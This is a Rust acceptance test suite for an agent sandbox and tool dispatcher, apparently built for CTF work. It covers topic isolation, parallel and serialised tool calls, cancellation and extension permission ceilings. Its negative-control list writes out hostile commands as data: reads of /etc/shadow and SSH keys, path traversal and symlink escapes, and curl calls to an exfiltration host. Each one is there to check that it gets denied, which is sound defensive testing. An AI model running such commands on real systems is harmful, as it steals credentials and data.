//! Handler v0.9.0 Phase 1 Part B Acceptance Suite (T99, T100, T107, T117).
//!
//! - T99: Honest platform isolation readiness, TopicJail negative controls (cross-topic read,
//!        root write, out-of-scope network, symlink escape, zero-execution on denial),
//!        and controlled retry strictly gated on structured `SandboxDenied` only.
//! - T100: Parallel read-only tool dispatch, write resource-lock serialization, cancellation,
//!         attempt_id tracking across retries, and honest structured error receipts.
//! - T107: Explicit N=10 cross-topic negative-control matrix with 0 leaks.
//! - T117: Extension (Skill/MCP/Plugin) discovery/loading/invocation/failure isolation.

use std::fs;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};

use async_trait::async_trait;
use chrono::Utc;
use handler_core::sha256_hex;
use handler_exec::{
    build_linux_bwrap_argv, evaluate_controlled_retry, AttemptEvidence, ExecOutcomeKind,
    ExecutionPlan, IsolationBackend, IsolationLevel, NetworkRequest, RetryDecision, SandboxRequest,
    TopicBoundary, TopicJailExecutor,
};
use handler_policy::{
    ApprovalChannelState, PermissionCeiling, PermissionMode, PermissionSnapshot, PolicyAction,
    PolicyEngine,
};
use handler_tools::{
    DispatchCall, ExecutionContext, ExtensionCatalog, ExtensionLifecycleState, HandlerTool,
    ResourceClaim, ToolCallContext, ToolDispatcher, ToolError, ToolReceipt, ToolReceiptStatus,
    ToolSpec, ValidatedInput,
};
use serde_json::{json, Value};
use tempfile::TempDir;
use tokio_util::sync::CancellationToken;

fn auto_snapshot() -> PermissionSnapshot {
    PermissionSnapshot {
        policy_revision: 1,
        mode: PermissionMode::ScopedAuto,
        ceiling: PermissionCeiling::ScopedNetworkExec,
        workspace_id: "ws-ctf".into(),
        topic_id: Some("topic_a".into()),
        agent_id: "lead".into(),
        approval_channel: ApprovalChannelState::InteractiveAvailable,
    }
}

fn make_plan(
    ws_root: &TempDir,
    argv: Vec<String>,
    allow_egress: bool,
    allowed_targets: Vec<String>,
    require_hard: bool,
    allow_fallback: bool,
) -> ExecutionPlan {
    let topic_dir = ws_root.path().join("challenges/web/topic_a");
    let ro_dir = topic_dir.join("attachments");
    let rw_dir = topic_dir.join("work");
    fs::create_dir_all(&ro_dir).unwrap();
    fs::create_dir_all(&rw_dir).unwrap();
    let boundary = TopicBoundary {
        workspace_root: ws_root.path().to_path_buf(),
        topic_id: "topic_a".into(),
        attachments_ro_dir: ro_dir,
        writable_dir: rw_dir,
        lane_id: None,
    };
    let digest = ExecutionPlan::compute_digest(&argv, &boundary, 1);
    ExecutionPlan {
        call_id: "call-exec-1".into(),
        attempt_id: "call-exec-1:att_1".into(),
        argv,
        canonical_args_digest: digest,
        workspace_id: "ws-ctf".into(),
        policy_revision: 1,
        permission_snapshot: auto_snapshot(),
        sandbox: SandboxRequest {
            require_hard_isolation: require_hard,
            allow_unisolated_fallback: allow_fallback,
            topic_boundary: boundary,
        },
        network: NetworkRequest {
            allow_egress,
            allowed_targets,
            requested_urls: Vec::new(),
        },
        timeout_ms: 3_000,
    }
}

#[tokio::test]
async fn t99_and_t107_topic_jail_honest_readiness_zero_cross_topic_leaks_and_controlled_retry() {
    let tmp = TempDir::new().unwrap();
    let topic_b_dir = tmp.path().join("challenges/web/topic_b");
    fs::create_dir_all(&topic_b_dir).unwrap();
    let secret_b = topic_b_dir.join("flag.txt");
    fs::write(&secret_b, "flag{topic_b_must_never_leak_998877}").unwrap();

    let exec = TopicJailExecutor::new();
    let cancel = CancellationToken::new();
    let readiness = exec.readiness();

    // Honest readiness check: never fake HardOsTopicJail if backend is None
    if readiness.backend == IsolationBackend::None {
        assert_eq!(readiness.isolation_level, IsolationLevel::Unisolated);
        // Requiring hard isolation without fallback MUST return BackendUnavailable with process_spawned == false
        let strict_plan = make_plan(
            &tmp,
            vec!["sh".into(), "-c".into(), "echo hello".into()],
            false,
            vec![],
            true,
            false,
        );
        let ev = exec.execute(&strict_plan, &cancel).await;
        assert_eq!(ev.outcome, ExecOutcomeKind::BackendUnavailable);
        assert_eq!(ev.isolation_level, IsolationLevel::Unisolated);
        assert!(!ev.process_spawned, "Must not spawn when hard isolation required & unavailable");
    }

    // Verify Linux bwrap argv builder properly isolates attachments RO, work RW, and --unshare-net
    let sample_plan = make_plan(
        &tmp,
        vec!["sh".into(), "-c".into(), "echo ok".into()],
        false,
        vec![],
        true,
        true,
    );
    let bwrap_args = build_linux_bwrap_argv(&sample_plan);
    assert!(bwrap_args.contains(&"--unshare-net".to_string()));
    assert!(bwrap_args.contains(&"--unshare-pid".to_string()));
    assert!(bwrap_args.contains(&"--die-with-parent".to_string()));
    assert!(bwrap_args.contains(&"--ro-bind".to_string()));

    // Create a symlink inside topic_a/work pointing to sibling topic_b/flag.txt
    #[cfg(unix)]
    {
        let link_in_work = tmp.path().join("challenges/web/topic_a/work/evil_link");
        let _ = fs::create_dir_all(link_in_work.parent().unwrap());
        std::os::unix::fs::symlink(&secret_b, &link_in_work).unwrap();
    }

    // T107: Explicit N=10 cross-topic / boundary / network negative controls — ZERO leaks & ZERO spawns
    let negative_cases: Vec<(&str, Vec<String>, bool, Vec<String>)> = vec![
        ("parent_traversal_read", vec!["sh".into(), "-c".into(), "cat ../../topic_b/flag.txt".into()], false, vec![]),
        ("abs_sibling_read", vec!["sh".into(), "-c".into(), format!("cat {}", secret_b.display())], false, vec![]),
        ("write_workspace_root", vec!["sh".into(), "-c".into(), format!("echo pwn > {}/pwned.txt", tmp.path().display())], false, vec![]),
        ("write_ro_attachments", vec!["sh".into(), "-c".into(), format!("echo x > {}/challenges/web/topic_a/attachments/tamper", tmp.path().display())], false, vec![]),
        ("symlink_escape_read", vec!["sh".into(), "-c".into(), "cat evil_link".into()], false, vec![]),
        ("read_etc_shadow", vec!["sh".into(), "-c".into(), "cat /etc/shadow".into()], false, vec![]),
        ("read_ssh_key", vec!["sh".into(), "-c".into(), "cat /home/user/.ssh/id_rsa".into()], false, vec![]),
        ("tamper_ctf_ledger", vec!["sh".into(), "-c".into(), "echo {} > ctf_ledger.json".into()], false, vec![]),
        ("egress_when_disabled", vec!["sh".into(), "-c".into(), "curl http://10.0.0.99/exfil".into()], false, vec![]),
        ("egress_out_of_scope", vec!["sh".into(), "-c".into(), "curl http://evil.attacker.invalid/steal".into()], true, vec!["10.0.0.1".into()]),
    ];

    let mut leaks = 0usize;
    for (label, argv, allow_net, scope) in &negative_cases {
        let plan = make_plan(&tmp, argv.clone(), *allow_net, scope.clone(), false, true);
        let ev = exec.execute(&plan, &cancel).await;
        assert!(
            matches!(ev.outcome, ExecOutcomeKind::BoundaryViolationDenied | ExecOutcomeKind::NetworkDenied),
            "Negative control `{label}` must be denied; got {:?}",
            ev.outcome
        );
        assert!(!ev.process_spawned, "Denied case `{label}` must have ZERO process execution");
        if ev.stdout.contains("topic_b_must_never_leak") {
            leaks += 1;
        }
        // Immutable redline denials must NEVER qualify for retry escalation!
        assert!(matches!(
            evaluate_controlled_retry(&ev),
            RetryDecision::ForbiddenImmutableRedline { .. }
        ));
    }
    assert_eq!(leaks, 0, "Zero cross-topic leaks across N={} negative controls", negative_cases.len());

    // Business non-zero exit code -> BusinessFailed, NEVER triggers sandbox escalation retry!
    let fail_plan = make_plan(&tmp, vec!["sh".into(), "-c".into(), "exit 7".into()], false, vec![], false, true);
    let fail_ev = exec.execute(&fail_plan, &cancel).await;
    assert_eq!(fail_ev.outcome, ExecOutcomeKind::BusinessFailed);
    assert_eq!(fail_ev.exit_code, Some(7));
    assert!(matches!(
        evaluate_controlled_retry(&fail_ev),
        RetryDecision::ForbiddenNonSandboxError { .. }
    ));

    // ONLY structured SandboxDenied (without immutable redline) may request scoped approval retry
    let synthetic_sandbox_denied = AttemptEvidence {
        call_id: "call-retry-1".into(),
        attempt_id: "call-retry-1:att_1".into(),
        executor_backend: IsolationBackend::LinuxBwrap,
        isolation_level: IsolationLevel::HardOsTopicJail,
        outcome: ExecOutcomeKind::SandboxDenied,
        exit_code: Some(126),
        stdout: String::new(),
        stderr: "Read-only file system".into(),
        raw_output_hash: sha256_hex(b"Read-only file system"),
        denial_reason: Some("Read-only file system".into()),
        non_escalatable_redline: false,
        process_spawned: true,
        cleaned_up: true,
        elapsed_ms: 12,
        timestamp: Utc::now().to_rfc3339(),
    };
    assert!(matches!(
        evaluate_controlled_retry(&synthetic_sandbox_denied),
        RetryDecision::RequiresScopedApproval { ref next_attempt_id, .. } if next_attempt_id == "call-retry-1:retry_2"
    ));
}

struct SleepReadTool;
#[async_trait]
impl HandlerTool for SleepReadTool {
    fn spec(&self) -> ToolSpec {
        let mut s = ToolSpec::conservative("sleep_read", json!({"type":"object"}));
        s.read_only = true;
        s.concurrency_safe = true;
        s.default_action = PolicyAction::Read;
        s.required_ceiling = PermissionCeiling::ReadOnly;
        s
    }
    fn validate(&self, input: &Value) -> Result<ValidatedInput, ToolError> {
        let res = input.get("resource").and_then(Value::as_str).unwrap_or("r").to_string();
        Ok(ValidatedInput {
            canonical_args: input.clone(),
            canonical_resource: res,
            argv: vec!["read".into()],
            network_destination: None,
        })
    }
    fn claims(&self, input: &ValidatedInput) -> Result<Vec<ResourceClaim>, ToolError> {
        Ok(vec![ResourceClaim::Read(input.canonical_resource.clone())])
    }
    async fn execute(&self, call: ToolCallContext, _ctx: ExecutionContext) -> Result<ToolReceipt, ToolError> {
        let ms = call.validated.canonical_args.get("ms").and_then(Value::as_u64).unwrap_or(60);
        tokio::time::sleep(Duration::from_millis(ms)).await;
        let body = format!("read_ok:{}", call.validated.canonical_resource);
        Ok(ToolReceipt {
            receipt_id: format!("r_{}", call.attempt_id),
            tool_call_id: call.tool_call_id,
            attempt_id: call.attempt_id,
            tool_name: "sleep_read".into(),
            namespace: "builtin".into(),
            version: "0.9.0".into(),
            status: ToolReceiptStatus::Succeeded,
            exit_code: Some(0),
            raw_output_hash: sha256_hex(body.as_bytes()),
            body,
            additional_context: None,
            dispatch_index: 0,
            completion_index: 0,
            elapsed_ms: ms,
            timestamp: Utc::now().to_rfc3339(),
        })
    }
}

struct TrackedWriteTool {
    active_writers: Arc<AtomicUsize>,
    max_concurrent_writers: Arc<AtomicUsize>,
    exec_count: Arc<AtomicUsize>,
}
#[async_trait]
impl HandlerTool for TrackedWriteTool {
    fn spec(&self) -> ToolSpec {
        let mut s = ToolSpec::conservative("tracked_write", json!({"type":"object"}));
        s.read_only = false;
        s.concurrency_safe = true; // relies strictly on ResourceClaim::Write lock serialization!
        s.default_action = PolicyAction::Write;
        s.required_ceiling = PermissionCeiling::WorkspaceWrite;
        s
    }
    fn validate(&self, input: &Value) -> Result<ValidatedInput, ToolError> {
        let res = input
            .get("resource")
            .and_then(Value::as_str)
            .ok_or_else(|| ToolError::InvalidInput("missing resource".into()))?
            .to_string();
        Ok(ValidatedInput {
            canonical_args: input.clone(),
            canonical_resource: res,
            argv: vec!["write".into()],
            network_destination: None,
        })
    }
    fn claims(&self, input: &ValidatedInput) -> Result<Vec<ResourceClaim>, ToolError> {
        Ok(vec![ResourceClaim::Write(input.canonical_resource.clone())])
    }
    async fn execute(&self, call: ToolCallContext, _ctx: ExecutionContext) -> Result<ToolReceipt, ToolError> {
        let cur = self.active_writers.fetch_add(1, Ordering::SeqCst) + 1;
        self.max_concurrent_writers.fetch_max(cur, Ordering::SeqCst);
        self.exec_count.fetch_add(1, Ordering::SeqCst);
        tokio::time::sleep(Duration::from_millis(45)).await;
        self.active_writers.fetch_sub(1, Ordering::SeqCst);
        let body = format!("wrote:{}", call.attempt_id);
        Ok(ToolReceipt {
            receipt_id: format!("w_{}", call.attempt_id),
            tool_call_id: call.tool_call_id,
            attempt_id: call.attempt_id,
            tool_name: "tracked_write".into(),
            namespace: "builtin".into(),
            version: "0.9.0".into(),
            status: ToolReceiptStatus::Succeeded,
            exit_code: Some(0),
            raw_output_hash: sha256_hex(body.as_bytes()),
            body,
            additional_context: None,
            dispatch_index: 0,
            completion_index: 0,
            elapsed_ms: 45,
            timestamp: Utc::now().to_rfc3339(),
        })
    }
}

#[tokio::test]
async fn t100_readonly_parallel_write_serial_cancel_and_attempt_tracking() {
    let tmp = TempDir::new().unwrap();
    let policy = PolicyEngine::default();
    let disp = Arc::new(ToolDispatcher::new(policy));
    let active_w = Arc::new(AtomicUsize::new(0));
    let max_w = Arc::new(AtomicUsize::new(0));
    let exec_count = Arc::new(AtomicUsize::new(0));

    disp.register(Arc::new(SleepReadTool));
    disp.register(Arc::new(TrackedWriteTool {
        active_writers: active_w.clone(),
        max_concurrent_writers: max_w.clone(),
        exec_count: exec_count.clone(),
    }));

    let ctx = ExecutionContext {
        workspace_root: tmp.path().to_path_buf(),
        cancel: CancellationToken::new(),
    };

    // 1. Three read-only calls (120ms, 40ms, 80ms) run in PARALLEL (< 200ms vs 240ms serial)
    //    AND dispatch_order vs completion_order are preserved separately!
    let t0 = Instant::now();
    let read_batch = disp
        .dispatch_batch(
            vec![
                DispatchCall { thread_id: "t1".into(), turn_id: "u1".into(), tool_call_id: "rc1".into(), attempt_index: 1, tool_name: "sleep_read".into(), raw_input: json!({"resource":"f1","ms":120}), snapshot: auto_snapshot() },
                DispatchCall { thread_id: "t1".into(), turn_id: "u1".into(), tool_call_id: "rc2".into(), attempt_index: 1, tool_name: "sleep_read".into(), raw_input: json!({"resource":"f2","ms":30}), snapshot: auto_snapshot() },
                DispatchCall { thread_id: "t1".into(), turn_id: "u1".into(), tool_call_id: "rc3".into(), attempt_index: 1, tool_name: "sleep_read".into(), raw_input: json!({"resource":"f3","ms":70}), snapshot: auto_snapshot() },
            ],
            ctx.clone(),
        )
        .await;
    let elapsed_reads = t0.elapsed();
    assert!(elapsed_reads < Duration::from_millis(210), "Reads must run in parallel; took {elapsed_reads:?}");
    assert_eq!(read_batch.receipts_by_dispatch_order[0].tool_call_id, "rc1");
    assert_eq!(read_batch.receipts_by_dispatch_order[1].tool_call_id, "rc2");
    assert_eq!(read_batch.completion_order_call_ids[0], "rc2", "Fastest read completes first");

    // 2. Three conflicting writes to the SAME resource serialize strictly (max_concurrent_writers == 1)
    let write_batch = disp
        .dispatch_batch(
            vec![
                DispatchCall { thread_id: "t1".into(), turn_id: "u1".into(), tool_call_id: "wc1".into(), attempt_index: 1, tool_name: "tracked_write".into(), raw_input: json!({"resource":"challenges/web/topic_a/work/out.txt"}), snapshot: auto_snapshot() },
                DispatchCall { thread_id: "t1".into(), turn_id: "u1".into(), tool_call_id: "wc2".into(), attempt_index: 1, tool_name: "tracked_write".into(), raw_input: json!({"resource":"challenges/web/topic_a/work/out.txt"}), snapshot: auto_snapshot() },
                DispatchCall { thread_id: "t1".into(), turn_id: "u1".into(), tool_call_id: "wc3".into(), attempt_index: 1, tool_name: "tracked_write".into(), raw_input: json!({"resource":"challenges/web/topic_a/work/out.txt"}), snapshot: auto_snapshot() },
            ],
            ctx.clone(),
        )
        .await;
    assert_eq!(max_w.load(Ordering::SeqCst), 1, "Same-resource writes MUST serialize");
    assert_eq!(write_batch.receipts_by_dispatch_order.len(), 3);

    // 3. Same tool_call_id with incremented attempt_index tracks distinct attempt_id
    let att2 = disp
        .dispatch_one(
            DispatchCall { thread_id: "t1".into(), turn_id: "u1".into(), tool_call_id: "wc1".into(), attempt_index: 2, tool_name: "tracked_write".into(), raw_input: json!({"resource":"challenges/web/topic_a/work/out.txt"}), snapshot: auto_snapshot() },
            0,
            ctx.clone(),
        )
        .await;
    assert_eq!(att2.tool_call_id, "wc1");
    assert_eq!(att2.attempt_id, "wc1:att_2");

    // 4. Cancelled call performs ZERO side effects and returns structured Cancelled receipt
    let before_cancel = exec_count.load(Ordering::SeqCst);
    let cancelled = CancellationToken::new();
    cancelled.cancel();
    let c_rcpt = disp
        .dispatch_one(
            DispatchCall { thread_id: "t1".into(), turn_id: "u1".into(), tool_call_id: "wc_cancel".into(), attempt_index: 1, tool_name: "tracked_write".into(), raw_input: json!({"resource":"challenges/web/topic_a/work/out.txt"}), snapshot: auto_snapshot() },
            0,
            ExecutionContext { workspace_root: tmp.path().to_path_buf(), cancel: cancelled },
        )
        .await;
    assert_eq!(c_rcpt.status, ToolReceiptStatus::Cancelled);
    assert!(c_rcpt.body.is_empty(), "Cancelled receipt must not forge normal body");
    assert_eq!(exec_count.load(Ordering::SeqCst), before_cancel);

    // 5. Unknown tool -> structured Unavailable receipt with empty body
    let unk = disp
        .dispatch_one(
            DispatchCall { thread_id: "t1".into(), turn_id: "u1".into(), tool_call_id: "unk1".into(), attempt_index: 1, tool_name: "no_such_tool".into(), raw_input: json!({}), snapshot: auto_snapshot() },
            0,
            ctx,
        )
        .await;
    assert_eq!(unk.status, ToolReceiptStatus::Unavailable);
    assert!(unk.body.is_empty());
}

#[test]
fn t117_extension_isolation_discovery_loading_ceiling_and_unavailable_honesty() {
    let tmp = TempDir::new().unwrap();
    let sdir = tmp.path().join("skills/xss-lab");
    fs::create_dir_all(&sdir).unwrap();
    fs::write(
        sdir.join("SKILL.md"),
        "---\nname: xss-lab\nsummary: XSS testing methodology\n---\n# XSS Playbook\nStep 1.\n",
    )
    .unwrap();

    let mut cat = ExtensionCatalog::new(vec![tmp.path().join("skills")]);
    cat.register_mcp_server("kali-mcp", true, PermissionCeiling::TopicBoundedExec);
    cat.register_mcp_server("offline-mcp", false, PermissionCeiling::ReadOnly);

    // Discovery indexes without loading body
    let hits = cat.search_skills("xss", 5);
    assert_eq!(hits.len(), 1);
    assert_eq!(hits[0].0, "xss-lab");

    // Loading a skill requiring higher ceiling than session MUST fail (skill cannot escalate!)
    assert!(cat.load_skill("xss-lab", PermissionCeiling::ReadOnly, PermissionCeiling::HostAdmin).is_err());

    // Loading within ceiling succeeds
    let body = cat.load_skill("xss-lab", PermissionCeiling::TopicBoundedExec, PermissionCeiling::ReadOnly).unwrap();
    assert!(body.contains("XSS Playbook"));

    // Uninstalled skill -> Unavailable
    assert!(cat.load_skill("missing-skill", PermissionCeiling::HostAdmin, PermissionCeiling::ReadOnly).is_err());

    // MCP server isolation: reachable + authorized OK; unreachable -> Unavailable; unauthorized -> Denied; missing -> Unavailable
    assert!(cat.check_mcp_invoke("kali-mcp", PermissionCeiling::TopicBoundedExec).is_ok());
    assert!(cat.check_mcp_invoke("kali-mcp", PermissionCeiling::ReadOnly).is_err());
    assert!(cat.check_mcp_invoke("offline-mcp", PermissionCeiling::HostAdmin).is_err());
    assert!(cat.check_mcp_invoke("ghost-mcp", PermissionCeiling::HostAdmin).is_err());

    // Audit log records every distinct lifecycle state
    let states: Vec<ExtensionLifecycleState> = cat.audit_log().iter().map(|r| r.state).collect();
    assert!(states.contains(&ExtensionLifecycleState::Discovered));
    assert!(states.contains(&ExtensionLifecycleState::Loaded));
    assert!(states.contains(&ExtensionLifecycleState::Invoked));
    assert!(states.contains(&ExtensionLifecycleState::Unavailable));
    assert!(states.contains(&ExtensionLifecycleState::Unauthorized));
}
